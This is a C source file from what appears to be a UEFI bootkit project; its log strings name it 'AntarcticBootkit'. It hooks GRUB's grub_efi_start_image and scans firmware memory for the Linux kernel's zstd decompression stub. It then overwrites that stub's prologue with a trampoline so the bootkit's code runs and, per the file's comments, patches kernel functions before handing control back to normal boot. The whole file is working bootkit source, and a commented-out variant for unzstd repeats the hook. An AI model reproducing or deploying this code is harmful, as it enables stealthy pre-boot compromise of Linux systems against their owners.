// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	@file

	Hooks Linux Grub Efi
**/



// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------
// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Uefi.h
// Root include file for Mde Package UEFI, UEFI_APPLICATION type modules. This is the include file for any module of type UEFI and UEFI_APPLICATION. Uefi modules only use types defined via this include file and can be ported easily to any environment.
#include <Uefi.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiBootServicesTableLib.h
// Provides a service to retrieve a pointer to the EFI Boot Services Table. Only available to DXE and UEFI module types.
#include <Library/UefiBootServicesTableLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiLib.h
// Provides library functions for common UEFI operations. Only available to DXE and UEFI module types. The UEFI Library provides functions and macros that simplify the development of UEFI Drivers and UEFI Applications. These functions and macros help manage EFI events, build simple locks utilizing EFI Task Priority Levels (TPLs), install EFI Driver Model related protocols, manage Unicode string tables for UEFI Drivers, and print messages on the console output and standard error devices.
#include <Library/UefiLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/BaseMemoryLib.h
// Provides copy memory, fill memory, zero memory, and GUID functions. The Base Memory Library provides optimized implementations for common memory-based operations. These functions should be used in place of coding your own loops to do equivalent common functions. This allows optimized library implementations to help increase performance.
#include <Library/BaseMemoryLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/MemoryAllocationLib.h
// Provides services to allocate and free memory buffers of various memory types and alignments. The Memory Allocation Library abstracts various common memory allocation operations. This library allows code to be written in a phase-independent manner because the allocation of memory in PEI, DXE, and SMM (for example) is done via a different mechanism. Using a common library interface makes it much easier to port algorithms from phase to phase.
#include <Library/MemoryAllocationLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/DevicePathLib.h
// Provides library functions to construct and parse UEFI Device Paths. This library provides defines, macros, and functions to help create and parse EFI_DEVICE_PATH_PROTOCOL structures.
#include <Library/DevicePathLib.h>



// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------
// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module0_PreBoot/Functions/Utils/Utils03Debug.h>
#include <Modules/Module1_Boot/Utils/Utils02Memory.h>
#include <Modules/Module1_Boot/Utils/Utils03Headers.h>
#include <Modules/Module1_Boot/Utils/Utils04Pattern.h>
#include <Modules/Module1_Boot/Utils/Utils05Address.h>
#include <Modules/Module1_Boot/Utils/Utils06Hooks.h>
#include <Modules/Module1_Boot/Utils/Utils07Signatures.h>
#include <Modules/Module1_Boot/Hooks/Hooks00Asm.h>
#include <Modules/Module1_Boot/Hooks/Hooks03Linux02Vmlinuz.h>



// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------
// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Protocol/LoadedImage.h
// UEFI 2.0 Loaded image protocol definition. Every EFI driver and application is passed an image handle when it is loaded. This image handle will contain a Loaded Image Protocol.
#include <Protocol/LoadedImage.h>



// START -> STRUCTURES ------------------------------------------------------------------------------------------------------------------------
// START -> STRUCTURES ------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module1_Boot/Structures/Structures01PortableExecutable.h>



// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------
// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------




/**
	@brief          Hook function intercepting grub_efi_start_image to locate and install a trampoline hook over the decompression stub function inside the vmlinuz image before transferring execution to the kernel.
	@details        This function is installed as a trampoline hook over the grub_efi_start_image prologue inside the loaded GRUB image. When GRUB attempts to launch an EFI image, execution is redirected here first. The hook begins by restoring the original bytes at the grub_efi_start_image patch site to prevent infinite recursion when the original is called through its saved pointer. It then performs a full UEFI memory map scan to locate the decompression stub function prologue inside the vmlinuz image currently loaded in memory. Once found, the real function start address is resolved from the pattern match location using Boot_UtilsAddress_FindStartAddressLinux(). A trampoline hook is then written over the resolved function prologue: the original bytes are backed up, the faux call template is copied in, and the absolute address slot inside the template is patched with the address of Boot_HooksLinuxKernel_Vmlinuz_ZstdDecompressDctx. When the decompression stub executes and hits the trampoline, execution will be redirected to the hook, which calls the original decompression function and then scans memory for kernel functions to patch. Finally, the original grub_efi_start_image is invoked through its saved pointer to preserve normal boot flow.


	@param[in]      ImageHandle                 Handle of the EFI image that GRUB is attempting to start.
	@param[out]     ExitDataSize                On return, holds the size in bytes of the ExitData buffer returned by the started image.
	@param[out]     ExitData                    On return, points to a buffer containing the exit data returned by the started image, if any.


	@retval         EFI_SUCCESS                 The image was started successfully and returned EFI_SUCCESS.
	@retval         Other                       Status code returned by the original grub_efi_start_image implementation.
**/
EFI_STATUS
Boot_HooksLinuxGrub_GrubEfiStartImage(
	IN              EFI_HANDLE                  ImageHandle,
	OUT             UINTN                       *ExitDataSize,
	OUT             CHAR16                      **ExitData
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	EFI_STATUS Status;
	VOID *FoundAddress = NULL;


	// ---------------------------------------------------------------------------------------------------------------------
	// Restore original bytes at the grub_efi_start_image patch site before calling through
	// This prevents infinite recursion when the original function is invoked via its saved pointer
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Restoring original bytes at grubx64 >> grub_efi_start_image patch site to prevent infinite recursion\r\n");

	Boot_UtilsMemory_CopyMemory(Global_UtilsHooks_OriginalPointer_Grubx64_GrubEfiStartImage, Global_UtilsHooks_BackupBytes_Grubx64_GrubEfiStartImage, sizeof(Global_UtilsHooks_FauxCallHookTemplate));
	
	

	// ---------------------------------------------------------------------------------------------------------------------
	// Scan the entire UEFI memory map for the decompression stub signature inside the vmlinuz image
	// At this point the vmlinuz has been loaded into memory by GRUB but the kernel has not yet been decompressed
	// The target pattern identifies the function that will be called to decompress the kernel payload
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Scanning UEFI memory map for vmlinuz >> zstd_decompress_dctx stub signature (pattern length: %u bytes)\r\n", (UINT32)sizeof(Global_UtilsSignatures_Signature_Vmlinuz_ZstdDecompressDctx));

	Status = Boot_UtilsPattern_FindPatternInMemoryMap(Global_UtilsSignatures_Signature_Vmlinuz_ZstdDecompressDctx, 0xCC, (UINT32)sizeof(Global_UtilsSignatures_Signature_Vmlinuz_ZstdDecompressDctx), &FoundAddress);

	// Pattern not found, log and continue without installing the decompression hook
	if (EFI_ERROR(Status) || FoundAddress == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - vmlinuz >> zstd_decompress_dctx stub pattern not found in memory map: %r (%llx).\r\n", Status, Status);
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Decompression hook will not be installed, kernel will boot unpatched\r\n");
	}

	// Pattern found, resolve function start and install trampoline hook
	else
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - vmlinuz >> zstd_decompress_dctx stub pattern found at %p\r\n", FoundAddress);

		// -----------------------------------------------------------------------------------------------------------------
		// Resolve the real function start address by walking backwards from the matched pattern location
		// Boot_UtilsAddress_FindStartAddressLinux scans upward from the pattern to locate the function prologue
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Resolving vmlinuz >> zstd_decompress_dctx function start by walking backwards from pattern match at %p\r\n", FoundAddress);

		Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx = Boot_UtilsAddress_FindStartAddressLinux((CONST UINT8*)0, NULL, (CONST UINT8*)FoundAddress);

		// Failed to resolve function start, cannot install hook safely
		if (Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx == NULL)
		{
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Could not resolve vmlinuz >> zstd_decompress_dctx function start from pattern match\r\n");
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Decompression hook will not be installed, kernel will boot unpatched\r\n");
		}

		// Function start resolved, install trampoline hook
		else
		{
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - vmlinuz >> zstd_decompress_dctx function start resolved at %p\r\n", Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx);

			// Address of our hook replacement for the decompression stub
			VOID *HookAddress = (VOID*)&Boot_HooksLinuxKernel_Vmlinuz_ZstdDecompressDctx;

			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Hook replacement address: %p\r\n", HookAddress);


			// -------------------------------------------------------------------------------------------------------------
			// Raise TPL to prevent preemption during the patch write sequence
			// This ensures the backup, template write and address patch are atomic from the firmware scheduler perspective
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Raising TPL to TPL_HIGH_LEVEL for atomic patch write sequence\r\n");

			EFI_TPL OldTpl = gBS->RaiseTPL(TPL_HIGH_LEVEL);


			// -------------------------------------------------------------------------------------------------------------
			// Back up the original bytes at the decompression stub prologue before overwriting
			// These bytes will be restored inside the hook before calling the original function
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Backing up %u original bytes at vmlinuz >> zstd_decompress_dctx prologue (%p)\r\n", (UINT32)sizeof(Global_UtilsHooks_FauxCallHookTemplate), Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx);

			CopyMem(Global_UtilsHooks_BackupBytes_Vmlinuz_ZstdDecompressDctx, Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


			// -------------------------------------------------------------------------------------------------------------
			// Write the faux call trampoline template over the decompression stub prologue
			// This overwrites the original function prologue with a sequence that redirects execution to our hook
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Writing faux call trampoline template (%u bytes) over vmlinuz >> zstd_decompress_dctx prologue at %p\r\n", (UINT32)sizeof(Global_UtilsHooks_FauxCallHookTemplate), Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx);

			Boot_UtilsMemory_CopyMemory(Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx, Global_UtilsHooks_FauxCallHookTemplate, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


			// -------------------------------------------------------------------------------------------------------------
			// Patch the absolute address slot inside the trampoline template with the address of our hook function
			// The template contains a placeholder that must be filled with the actual hook address before execution reaches it
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Patching absolute address slot at offset 0x%x inside trampoline template with hook address %p\r\n", (UINT32)Global_UtilsHooks_FauxCallHookTemplateAddressOffset, HookAddress);

			Boot_UtilsMemory_CopyMemory((UINT8*)Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx + Global_UtilsHooks_FauxCallHookTemplateAddressOffset, (UINTN*)&HookAddress, sizeof(UINTN));


			// -------------------------------------------------------------------------------------------------------------
			// Restore TPL to allow normal firmware scheduling to resume
			gBS->RestoreTPL(OldTpl);

			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - TPL restored, trampoline hook installed successfully over vmlinuz >> zstd_decompress_dctx at %p -> %p\r\n", Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx, HookAddress);
		}
	}



	/*
	// ---------------------------------------------------------------------------------------------------------------------
	// Scan the entire UEFI memory map for the decompression stub signature inside the vmlinuz image
	// At this point the vmlinuz has been loaded into memory by GRUB but the kernel has not yet been decompressed
	// The target pattern identifies the function that will be called to decompress the kernel payload
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Scanning UEFI memory map for vmlinuz >> unzstd stub signature (pattern length: %u bytes)\r\n", (UINT32)sizeof(Global_UtilsSignatures_Signature_Vmlinuz_Unzstd));

	Status = Boot_UtilsPattern_FindPatternInMemoryMap(Global_UtilsSignatures_Signature_Vmlinuz_Unzstd, 0xCC, (UINT32)sizeof(Global_UtilsSignatures_Signature_Vmlinuz_Unzstd), &FoundAddress);

	// Pattern not found, log and continue without installing the decompression hook
	if (EFI_ERROR(Status) || FoundAddress == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - vmlinuz >> unzstd stub pattern not found in memory map: %r\r\n", Status);
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Decompression hook will not be installed, kernel will boot unpatched\r\n");
	}

	// Pattern found, resolve function start and install trampoline hook
	else
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - vmlinuz >> unzstd stub pattern found at %p\r\n", FoundAddress);

		// -----------------------------------------------------------------------------------------------------------------
		// Resolve the real function start address by walking backwards from the matched pattern location
		// Boot_UtilsAddress_FindStartAddressLinux scans upward from the pattern to locate the function prologue
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Resolving vmlinuz >> unzstd function start by walking backwards from pattern match at %p\r\n", FoundAddress);

		Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd = Boot_UtilsAddress_FindStartAddressLinux((CONST UINT8*)0, NULL, (CONST UINT8*)FoundAddress);

		// Failed to resolve function start, cannot install hook safely
		if (Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd == NULL)
		{
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Could not resolve vmlinuz >> unzstd function start from pattern match\r\n");
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Decompression hook will not be installed, kernel will boot unpatched\r\n");
		}

		// Function start resolved, install trampoline hook
		else
		{
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - vmlinuz >> unzstd function start resolved at %p\r\n", Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd);

			// Address of our hook replacement for the decompression stub
			VOID *HookAddress = (VOID*)&Boot_HooksLinuxKernel_Vmlinuz_Unzstd;

			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Hook replacement address: %p\r\n", HookAddress);


			// -------------------------------------------------------------------------------------------------------------
			// Raise TPL to prevent preemption during the patch write sequence
			// This ensures the backup, template write and address patch are atomic from the firmware scheduler perspective
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Raising TPL to TPL_HIGH_LEVEL for atomic patch write sequence\r\n");

			EFI_TPL OldTpl = gBS->RaiseTPL(TPL_HIGH_LEVEL);


			// -------------------------------------------------------------------------------------------------------------
			// Back up the original bytes at the decompression stub prologue before overwriting
			// These bytes will be restored inside the hook before calling the original function
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Backing up %u original bytes at vmlinuz >> unzstd prologue (%p)\r\n", (UINT32)sizeof(Global_UtilsHooks_FauxCallHookTemplate), Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd);

			CopyMem(Global_UtilsHooks_BackupBytes_Vmlinuz_Unzstd, Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


			// -------------------------------------------------------------------------------------------------------------
			// Write the faux call trampoline template over the decompression stub prologue
			// This overwrites the original function prologue with a sequence that redirects execution to our hook
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Writing faux call trampoline template (%u bytes) over vmlinuz >> unzstd prologue at %p\r\n", (UINT32)sizeof(Global_UtilsHooks_FauxCallHookTemplate), Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd);

			Boot_UtilsMemory_CopyMemory(Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd, Global_UtilsHooks_FauxCallHookTemplate, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


			// -------------------------------------------------------------------------------------------------------------
			// Patch the absolute address slot inside the trampoline template with the address of our hook function
			// The template contains a placeholder that must be filled with the actual hook address before execution reaches it
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Patching absolute address slot at offset 0x%x inside trampoline template with hook address %p\r\n", (UINT32)Global_UtilsHooks_FauxCallHookTemplateAddressOffset, HookAddress);

			Boot_UtilsMemory_CopyMemory((UINT8*)Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd + Global_UtilsHooks_FauxCallHookTemplateAddressOffset, (UINTN*)&HookAddress, sizeof(UINTN));


			// -------------------------------------------------------------------------------------------------------------
			// Restore TPL to allow normal firmware scheduling to resume
			gBS->RestoreTPL(OldTpl);

			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - TPL restored, trampoline hook installed successfully over vmlinuz >> unzstd at %p -> %p\r\n", Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd, HookAddress);
		}
	}
	*/



	// ---------------------------------------------------------------------------------------------------------------------
	// Call the original grub_efi_start_image through the saved function pointer to preserve normal boot flow
	// At this point the decompression hook is installed and will fire when GRUB hands control to the vmlinuz stub
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxGrub.c] (GrubEfiStartImage) - Calling original grubx64 >> grub_efi_start_image\r\n");

	Status = ((Global_UtilsHooks_OriginalFunction_GrubEfiStartImage)Global_UtilsHooks_OriginalPointer_Grubx64_GrubEfiStartImage)(ImageHandle, ExitDataSize, ExitData);


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return Status;
}



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
